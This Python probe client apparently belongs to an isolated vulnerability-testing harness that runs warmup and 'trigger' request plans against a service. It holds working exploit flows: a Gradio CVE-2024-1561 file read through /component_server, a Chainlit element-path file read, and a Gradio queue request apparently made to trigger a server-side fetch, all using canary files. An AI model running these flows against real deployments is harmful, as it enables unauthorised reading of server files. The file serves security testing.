"""Probe client that runs INSIDE the isolated bridge ("integration" network alias).

Executes benign warmup traffic and the frozen-trigger-phase synthetic test
against the product service, and writes structured results to /oa_out/.
Usage (via docker exec):
    python3 /client/client.py <phase> <plan.json> <out.json>
phases: health | benign | trigger
"""
import base64
import json
import sys
import time
import urllib.error
import urllib.request


def request(method, url, headers=None, body=None, timeout=25):
    req = urllib.request.Request(url, data=body, headers=headers or {}, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return {"status": r.status, "body": r.read().decode("utf-8", "replace")}
    except urllib.error.HTTPError as e:
        return {"status": e.code, "body": e.read().decode("utf-8", "replace")[:600]}
    except Exception as e:
        return {"status": None, "body": f"{type(e).__name__}: {e}"[:300]}


def _subst(obj, captured):
    if isinstance(obj, str):
        for k, v in captured.items():
            obj = obj.replace("{" + k + "}", str(v))
        return obj
    if isinstance(obj, dict):
        return {k: _subst(v, captured) for k, v in obj.items()}
    if isinstance(obj, list):
        return [_subst(v, captured) for v in obj]
    return obj


def render(step, plan):
    """Materialize one request step from the plan (marker/canary substitutions)."""
    captured = plan.get("_captured") or {}
    step = _subst(step, captured)
    headers = dict(step.get("headers") or {})
    body = None
    if "json" in step:
        body = json.dumps(step["json"]).encode()
        headers.setdefault("Content-Type", "application/json")
    elif "body_b64" in step:
        body = base64.b64decode(step["body_b64"])
        headers.setdefault("Content-Type", step.get("content_type", "application/octet-stream"))
    elif "body" in step:
        body = step["body"].encode()
        headers.setdefault("Content-Type", step.get("content_type", "text/plain"))
    if "multipart" in step:
        boundary = "----heldoutBoundary42"
        parts = []
        for field in step["multipart"].get("fields", []):
            parts.append(
                f'--{boundary}\r\nContent-Disposition: form-data; name="{field["name"]}"\r\n\r\n{field["value"]}\r\n'
            )
        f = step["multipart"]["file"]
        parts.append(
            f'--{boundary}\r\nContent-Disposition: form-data; name="{f.get("name", "files")}"; '
            f'filename="{f["filename"]}"\r\nContent-Type: {f.get("type", "text/plain")}\r\n\r\n{f["content"]}\r\n'
        )
        parts.append(f"--{boundary}--\r\n")
        body = "".join(parts).encode()
        headers["Content-Type"] = f"multipart/form-data; boundary={boundary}"
    return step["method"], f"{plan['base_url']}{step['path']}", headers, body


def run_steps(steps, plan, out_name, results):
    recs = []
    captured = plan.setdefault("_captured", {})
    for step in steps:
        if "sleep" in step:
            time.sleep(step["sleep"])
            continue
        if step.get("mode") == "chainlit":
            recs.append(chainlit_flow(step, plan))
            continue
        if step.get("mode") == "gradio_queue":
            recs.append(gradio_queue_flow(step, plan))
            continue
        if step.get("mode") == "gradio_component_server":
            recs.append(gradio_component_server_flow(step, plan))
            continue
        method, url, headers, body = render(step, plan)
        r = request(method, url, headers, body)
        recs.append({"name": step.get("name", step["path"]), "method": method, "path": step["path"],
                     "status": r["status"], "body": r["body"][:500]})
        if step.get("capture_json_field") and r["status"] == 200:
            try:
                js = json.loads(r["body"])
                val = js
                for part in step["capture_json_field"].split("."):
                    val = val.get(part) if isinstance(val, dict) else None
                if val is not None:
                    captured[step.get("capture_as") or step["capture_json_field"].split(".")[-1]] = val
            except Exception:
                pass
        if step.get("followup_get_query"):
            time.sleep(0.5)
            r2 = request("GET", f"{plan['base_url']}" + _subst(step["followup_get_query"], captured))
            recs.append({"name": step.get("name", step["path"]) + ":followup", "method": "GET",
                         "path": step["followup_get_query"], "status": r2["status"], "body": r2["body"][:500]})
    results[out_name] = recs


def chainlit_flow(step, plan):
    out = {"name": "chainlit-element-file-read", "mode": "chainlit"}
    base = plan["base_url"]
    import socketio as _sio
    events = []
    sio = _sio.Client(logger=False, engineio_logger=False)

    @sio.on("element")
    def _on_new_element(data):
        events.append(data)

    sid = "ho-sess-1"
    sio.connect(base, auth={"sessionId": sid, "clientType": "web", "userEnv": "{}"}, socketio_path="/ws/socket.io", transports=["polling"], wait_timeout=15)
    out["sid"] = sid
    element = {"id": "ho-elem-1", "type": "custom", "name": "ho-probe", "display": "inline",
               "props": {"note": "probe"}, "path": plan.get("element_read_path")}
    import requests as _rq
    r = _rq.put(f"{base}/project/element", json={"sessionId": sid, "element": element}, timeout=15)
    out["put"] = {"status": r.status_code, "body": r.text[:300]}
    key = None
    deadline = time.time() + 8
    while time.time() < deadline and key is None:
        for el in events:
            if isinstance(el, dict) and el.get("chainlitKey"):
                key = el.get("chainlitKey")
        time.sleep(0.5)
    out["element_key"] = key
    if key:
        r2 = _rq.get(f"{base}/project/file/{key}", params={"session_id": sid}, timeout=15)
        out["fetch"] = {"status": r2.status_code, "body": r2.text[:400]}
    else:
        out["fetch"] = {"status": None, "body": "no new_element event"}
    try:
        sio.disconnect()
    except Exception:
        pass
    out["status"] = (out.get("fetch") or {}).get("status") or out["put"]["status"]
    return out


def gradio_component_server_flow(step, plan):
    """CVE-2024-1561: /component_server invokes any Component method with
    attacker-controlled args; move_resource_to_block_cache copies an arbitrary
    server file into the gradio cache, which /file= then serves back."""
    out = {"name": "component-server-lfi", "mode": "gradio_component_server"}
    base = plan["base_url"]
    r = request("GET", f"{base}/config")
    comp_id = None
    try:
        cfg = json.loads(r["body"])
        for c in cfg.get("components", []):
            if c.get("type") == "file":
                comp_id = c.get("id")
                break
    except Exception:
        pass
    out["component_id"] = comp_id
    if comp_id is None:
        out.update({"status": None, "error": "no file component in /config"})
        return out
    payload = {"component_id": comp_id, "fn_name": "move_resource_to_block_cache",
               "session_hash": "hosess", "data": plan.get("component_read_path", "/tmp/canary.txt")}
    r2 = request("POST", f"{base}/component_server", {"Content-Type": "application/json"},
                 json.dumps(payload).encode())
    out["component_server"] = {"status": r2["status"], "body": r2["body"][:300]}
    cache_path = None
    try:
        resp = json.loads(r2["body"])
        if isinstance(resp, str):
            cache_path = resp
        elif isinstance(resp, dict):
            cache_path = (resp.get("path") or (resp.get("value") or {}).get("path")
                          or (resp.get("file_data") or {}).get("path"))
    except Exception:
        pass
    out["cache_path"] = cache_path
    if cache_path:
        r3 = request("GET", f"{base}/file={cache_path}")
        out["fetch"] = {"status": r3["status"], "body": r3["body"][:400]}
    else:
        out["fetch"] = {"status": None, "body": "no cache path"}
    out["status"] = (out.get("fetch") or {}).get("status") or out["component_server"]["status"]
    return out


def gradio_queue_flow(step, plan):
    out = {"name": "gradio-queue-join", "mode": "gradio_queue"}
    base = plan["base_url"]
    sess = "hosess" + str(int(time.time()) % 100000)
    payload = {"data": step["data"], "fn_index": step.get("fn_index", 0),
               "session_hash": sess, "trigger_id": 0}
    r = request("POST", f"{base}/queue/join", {"Content-Type": "application/json"},
                json.dumps(payload).encode())
    out["join"] = {"status": r["status"], "body": r["body"][:300]}
    # drain the SSE queue for a few seconds to let the server-side URL fetch happen
    chunks = []
    try:
        with urllib.request.urlopen(f"{base}/queue/data?session_hash={sess}", timeout=6) as resp:
            end = time.time() + 5
            while time.time() < end:
                chunk = resp.read1(4096) if hasattr(resp, "read1") else resp.read(4096)
                if not chunk:
                    break
                chunks.append(chunk.decode("utf-8", "replace"))
    except Exception:
        pass
    out["stream"] = "".join(chunks)[:600]
    out["status"] = out["join"]["status"]
    return out


def main():
    phase, plan_path, out_path = sys.argv[1], sys.argv[2], sys.argv[3]
    with open(plan_path) as fh:
        plan = json.load(fh)
    results = {"phase": phase, "at": time.time()}
    try:
        if phase == "health":
            h = plan["health"]
            r = request("GET", f"{plan['base_url']}{h['path']}", timeout=15)
            results["ok"] = r["status"] == 200
            results["status"] = r["status"]
            results["body"] = r["body"][:200]
        elif phase == "bootstrap":
            run_steps(plan.get("bootstrap_steps", []), plan, "bootstrap", results)
            results["ok"] = True
        elif phase == "benign":
            run_steps(plan["benign"], plan, "benign", results)
            oks = []
            for st, x in zip(plan["benign"], results["benign"]):
                if st.get("optional") or x.get("mode"):
                    continue
                s = x.get("status")
                if st.get("expect_challenge"):
                    oks.append(s in (401, 403))
                else:
                    oks.append(s is not None and 200 <= s < 300)
            results["ok"] = bool(oks) and all(oks)
        elif phase == "trigger":
            run_steps(plan["trigger_steps"], plan, "trigger", results)
            results["ok"] = True
    except Exception as exc:
        import traceback
        results["error"] = f"{type(exc).__name__}: {exc}"
        results["traceback"] = traceback.format_exc()[-1500:]
        results["ok"] = False
    with open(out_path, "w") as fh:
        results["_captured"] = plan.get("_captured", {})
        json.dump(results, fh, indent=2)
    print(json.dumps({"ok": results.get("ok"), "n": len(results.get(phase, [])) if phase in results else 1}))


if __name__ == "__main__":
    main()
